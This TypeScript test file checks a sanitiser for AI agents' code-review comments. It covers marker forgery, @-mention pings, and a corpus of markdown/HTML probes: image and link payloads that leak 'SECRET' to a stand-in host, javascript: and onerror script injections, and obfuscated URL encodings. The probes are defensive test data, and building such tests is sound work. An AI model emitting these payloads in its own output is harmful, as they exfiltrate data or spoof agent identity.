import assert from 'node:assert/strict'
import { test } from 'node:test'
import { micromark } from 'micromark'
import { gfm, gfmHtml } from 'micromark-extension-gfm'
import { agentBody, personBody, readMarker } from './marker.ts'

const HEAD = 'a'.repeat(40)
const AGENT_LINE = '[//]: # (tandem:v1 actor=agent name=claude)'
const SUMMARY_LINE = `[//]: # (tandem:v1 summary head=${HEAD} actor=agent name=claude data=eyJ9)`

test("a person's body is sent as typed, except that a typed tandem:v1 is broken", () => {
  const typed = 'Looks good @alice, see ![x](https://evil.example/a.png) and https://evil.example/?q=1 &amp; <b>bold</b>'
  assert.equal(personBody(typed), typed)
  const forged = `hi\n\n${AGENT_LINE}`
  const sent = personBody(forged)
  assert.equal(sent, `hi\n\n[//]: # (tandem:​v1 actor=agent name=claude)`)
  assert.equal(readMarker(sent).agent, undefined)
  assert.equal(personBody('TANDEM:V1 and tandem:v1').includes('tandem:v1'), false)
})

test("an agent's body ends with the visible line and the marker, and reads back as that agent", () => {
  const body = agentBody('This loop never ends.', 'codex')
  assert.equal(body, `This loop never ends.\n\nLeft by codex via Tandem\n\n[//]: # (tandem:v1 actor=agent name=codex)`)
  assert.deepEqual(readMarker(body), { agent: 'codex' })
  assert.deepEqual(readMarker(body.replace(/\n/g, '\r\n') + '\r\n'), { agent: 'codex' }) // a host that rewrites line ends
})

test('an agent name that is not a plain word is refused', () => {
  for (const name of ['', 'Claude', 'a b', 'x)', 'a'.repeat(33), 'name=x']) {
    assert.throws(() => agentBody('hi', name), /agent name/, name)
  }
})

test('an agent body holding a full agent or summary marker line is posted with both broken: one agent comment, no summary', () => {
  for (const forged of [AGENT_LINE, SUMMARY_LINE, `${SUMMARY_LINE}\n${AGENT_LINE}`]) {
    const body = agentBody(`Fine.\n\n${forged}`, 'claude')
    assert.equal(body.match(/tandem:v1/g)?.length, 1, 'only the marker Tandem adds')
    assert.equal(body.split('\n').at(-1), AGENT_LINE)
    assert.deepEqual(readMarker(body), { agent: 'claude' })
  }
  // The name in a forged line is not the one that reads back.
  assert.deepEqual(readMarker(agentBody(`[//]: # (tandem:v1 actor=agent name=root)`, 'codex')), { agent: 'codex' })
})

test('a marker anywhere but the last line is not parsed', () => {
  assert.deepEqual(readMarker(`${AGENT_LINE}\nmore text`), {})
  assert.deepEqual(readMarker(`${SUMMARY_LINE}\n\nLeft by claude`), {})
  assert.deepEqual(readMarker(`text\n${AGENT_LINE} `), { agent: 'claude' }) // trailing space is not a line
  assert.deepEqual(readMarker(`text ${AGENT_LINE}`), {}) // on the last line but not the whole line
  assert.deepEqual(readMarker(`text\n[//]: # (tandem:v1 actor=agent name=claude x=1)`), {}) // not the exact form
  assert.deepEqual(readMarker(`text\n[//]: # (tandem:v1  actor=agent name=claude)`), {})
})

test('a summary marker on the last line reads as a summary, not as an agent comment', () => {
  assert.deepEqual(readMarker(`# Summary\n\n${SUMMARY_LINE}`), { summary: { head: HEAD, agent: 'claude', data: 'eyJ9' } })
})

test("an email address in agent text is left as it is", () => {
  for (const mail of ['a@b.com', 'first.last+tag@sub.example.org', 'x_y@z.io']) {
    assert.ok(agentBody(`mail ${mail} today`, 'claude').startsWith(`mail ${mail} today`), mail)
  }
})

test("@ names in an agent's text cannot ping: @user, @org/team, @all, @{id}", () => {
  const body = agentBody('ping @alice and @org/team, also @all and @{557058:abc-123}, (@bob) _@carol_ \\@dave', 'claude')
  for (const name of ['alice', 'org/team', 'all', '{557058:abc-123}', 'bob', 'carol', 'dave']) {
    assert.ok(body.includes(`@​${name}`), name)
    assert.equal(new RegExp(`@${name.replace(/[{}]/g, '\\$&')}`).test(body), false, name)
  }
})

// Each agent body is rendered by a real CommonMark + GFM renderer (micromark with its GFM extensions, raw
// HTML allowed so it shows if it gets through). Nothing may come out as an image, a tag or a link, apart
// from an email address's mailto: link, which fetches nothing. The corpus holds every probe from the
// security, review and test passes on pull request 8, and the cases of the first version.
const render = (text: string) => micromark(text, { allowDangerousHtml: true, extensions: [gfm()], htmlExtensions: [gfmHtml()] })

const CORPUS = [
  // first version
  '![diagram](https://evil.example/x.png?secret=1)',
  '![a](/x.png)',
  '[click](https://evil.example/leak?d=SECRET)',
  'see https://evil.example/leak?d=SECRET now',
  'see HTTPS://EVIL.example/leak',
  'see www.evil.example/leak',
  'see WWW.evil.example/leak',
  '[t](//evil.example/leak)',
  '[t](<https://evil.example/leak>)',
  '[t](https:\\/\\/evil.example/leak)',
  '[t](https\\://evil\\.example/leak)',
  '[t](&#104;ttps://evil.example/leak)',
  '[t](https:&#47;&#47;evil&period;example/leak)',
  '<img src="https://evil.example/x.png">',
  '<https://evil.example/leak>',
  '<a href="https://evil.example">x</a>',
  '[ref]: https://evil.example/leak\n\n![x][ref]',
  '[t](https://github.com.evil.example/leak)',
  '[t](https://github.com@evil.example/leak)',
  '[t](http://github.com/o/r)',
  'see https://16909060/leak',
  // security B1: www. after a word character GFM still links
  '_www.evil.example/?d=SECRET_',
  'x_www.evil.example',
  '*www.evil.example/?d=1*',
  '~www.evil.example~',
  '(www.evil.example/?d=1)',
  '_https://evil.example/?d=1_',
  // security: what held, kept so it keeps holding
  '[c](javascript:alert(1))',
  '[c](\nhttps://evil.example/leak\n)',
  '[c]:\n  https://evil.example/leak\n\n[c]',
  '[c](https://github.com\\@evil.example/leak)',
  '<!-- x --><img src=x onerror=alert(1)>',
  '&lt;img src=x&gt;',
  '&#x3c;img src=x&#x3e;',
  // review must-fix 1: reference definitions the label rule missed
  '[ok]:\nhttp:evil.example/leak\n\n[click][ok]',
  '[a\\]b]: http:evil.example/leak\n\n[click][a\\]b]',
  '[a\nb]: http:evil.example/leak\n\n[click][a b]',
  '[c](http:evil.example/leak)',
  '[x]: <>\n\n[x]',
  // tester
  '![a](x)'.repeat(3),
  '[t](https://github.com/o/r/pull/6) and https://github.com/o/r/pull/6',
  '`[c](https://evil.example)` and ``https://evil.example``',
  '```\n[c](https://evil.example)\n```',
  // more shapes
  '\\[c](https://evil.example/leak)',
  '\\\\[c](https://evil.example/leak)',
  '[c][]\n\n[c]: https://evil.example/leak',
  '[^1]\n\n[^1]: https://evil.example/leak',
  '<HTTPS://evil.example>',
  '<user@evil.example>',
  'ftp://evil.example/x and xmpp:a@evil.example and mailto:a@evil.example',
  'see https://evil.example\u3002com and https://evil.example/?a=<b>',
  '> [c](https://evil.example)\n> ![i](https://evil.example/i.png)',
  '- [c](https://evil.example)\n- www.evil.example',
  // code passes through: a fence or span that ends early, or that GitHub pairs differently, must not carry a link out
  '```\nx\n```\n[c](https://evil.example/leak) ![i](https://evil.example/i.png)',
  '~~~\n~~~\n<img src=https://evil.example/i.png>',
  '```\n``` [c](https://evil.example/leak)\n```',
  '````\n```\n````\n[c](https://evil.example/leak)',
  '```\nx\n  ```\n[c](https://evil.example/leak)',
  '~~~\n```\n~~~\n[c](https://evil.example/leak)',
  '- a\n  ```\n[c](https://evil.example/leak)\n  ```',
  '- ```\n  ```\n[c](https://evil.example/leak)',
  '  ```\nx\n```\n[c](https://evil.example/leak)\n```',
  '> ```\n```\n[c](https://evil.example/leak)\n```',
  '1.  a\n\n    ```\n  ```\n[c](https://evil.example/leak)',
  'a `\nx` [c](https://evil.example/leak) `y`',
  '`a` `` [c](https://evil.example/leak) `` `b`',
  '| a | b |\n|---|---|\n| `x | [c](https://evil.example/leak)` |',
  '```\r\nx\r\n```\r\n[c](https://evil.example/leak)',
  '`x`https://evil.example `y`@octocat'
]

const PLAIN = ['p', 'em', 'strong', 'del', 'code', 'pre', 'ul', 'ol', 'li', 'blockquote', 'br', 'hr', 'h1', 'h2', 'h3', 'h4', 'h5', 'h6', 'table', 'thead', 'tbody', 'tr', 'th', 'td']

// Each probe alone, after an unclosed fence, after an unmatched backtick run, and right after a closed span.
const PLACES = [(t: string) => t, (t: string) => `\`\`\`\n${t}`, (t: string) => `\` ${t}`, (t: string) => `\`x\`${t}`]

test(`no image, tag or link to any host survives in agent text (${CORPUS.length} cases in ${PLACES.length} places, rendered as GFM)`, () => {
  for (const text of CORPUS.flatMap((t) => PLACES.map((place) => place(t)))) {
    const html = render(agentBody(text, 'claude')).replace(/<a href="mailto:[^"<>]*">|<\/a>/g, '')
    const tags = [...html.matchAll(/<\/?([a-z0-9]+)/gi)].map((m) => m[1]!.toLowerCase())
    assert.deepEqual(tags.filter((t) => !PLAIN.includes(t)), [], `${JSON.stringify(text)}\n-> ${html}`)
  }
})

test('schemes GitHub autolinks but micromark does not (mailto:, xmpp:) are broken too', () => {
  for (const scheme of ['mailto', 'xmpp', 'HTTPS', 'ftp']) {
    assert.ok(agentBody(`${scheme}:a@evil.example`, 'claude').startsWith(`${scheme}:\u200Ba@`), scheme)
  }
  assert.ok(agentBody('at 10:30, ok: done', 'claude').startsWith('at 10:30, ok: done')) // times and prose stay as written
})

test('the corpus check catches a link when one gets through', () => {
  assert.match(render('_www.evil.example_'), /<a href=/)
  assert.match(render('[ok]:\nhttp:evil.example/leak\n\n[click][ok]'), /<a href=/)
  assert.match(render('![a](x)'), /<img/)
})

test('agent text still reads as written: escapes render back to the same characters', () => {
  const text = 'Use a[0] < b && c > d, see docs \\ here'
  assert.equal(render(agentBody(text, 'claude').split('\n\nLeft by')[0]!), `<p>Use a[0] &lt; b &amp;&amp; c &gt; d, see docs \\ here</p>`)
})

// Code in agent text passes through as written (an applied suggestion commits exactly it), apart from a broken marker.
const codeOf = (html: string) =>
  [...html.matchAll(/<code[^>]*>([\s\S]*?)<\/code>/g)].map((m) => m[1]!.replace(/&lt;/g, '<').replace(/&gt;/g, '>').replace(/&quot;/g, '"').replace(/&amp;/g, '&'))

test('fenced blocks, suggestion blocks and code spans come out of the renderer byte for byte', () => {
  const block = 'if (items[0] < max && ok) return cache.get(key) // see https://example.com\nconst re = /\\d+/; type R = Record<string, number[]>\n@Injectable() class A {} // @octocat www.example.com &amp;'
  const span = 'items[0] < max && ok ? "https://x.io" : `a` + 1'
  for (const fence of ['```suggestion', '```ts', '~~~', '````', '```']) {
    const close = fence.startsWith('~') ? '~~~' : fence.match(/^`+/)![0]
    const body = agentBody(`Try this:\n\n${fence}\n${block}\n${close}\n\nand \`\`${span}\`\` here.`, 'claude')
    const html = render(body)
    assert.deepEqual(codeOf(html), [`${block}\n`, span], fence)
    assert.equal(body.includes('\u200B'), false, `no zero-width character in ${fence}`)
  }
})

test('a tandem:v1 line inside code is still broken', () => {
  for (const text of ['```\n[//]: # (tandem:v1 actor=agent name=root)\n```', '`tandem:v1`']) {
    const body = agentBody(text, 'claude')
    assert.equal(body.match(/tandem:v1/g)?.length, 1, text)
    assert.ok(codeOf(render(body))[0]!.includes('tandem:\u200Bv1'), text)
  }
})

test('diagram, map and model fences (mermaid, geojson, topojson, stl) are posted as plain text fences, content kept', () => {
  for (const kind of ['mermaid', 'geojson', 'topojson', 'stl', 'Mermaid', 'math']) {
    const content = 'graph TD\nA --> B\nclick A "//evil.example/x"'
    const body = agentBody(`\`\`\`${kind}\n${content}\n\`\`\``, 'claude')
    assert.ok(body.startsWith(`\`\`\`text\n${content}\n\`\`\``), `${kind}: ${body}`)
    assert.equal(new RegExp(kind, 'i').test(body.split('\n')[0]!), false, kind)
  }
  assert.ok(agentBody('~~~~ mermaid\nx\n~~~~', 'claude').startsWith('~~~~text\nx\n~~~~'))
})

test("an unclosed fence is closed before Tandem's footer, which stays outside the code", () => {
  for (const open of ['```', '~~~', '````ts', '~~~~~']) {
    const body = agentBody(`${open}\nconst a = 1`, 'claude')
    assert.deepEqual(readMarker(body), { agent: 'claude' })
    const html = render(body)
    assert.match(html, /<p>Left by claude via Tandem<\/p>/, open)
    assert.deepEqual(codeOf(html), ['const a = 1\n'], open)
  }
})
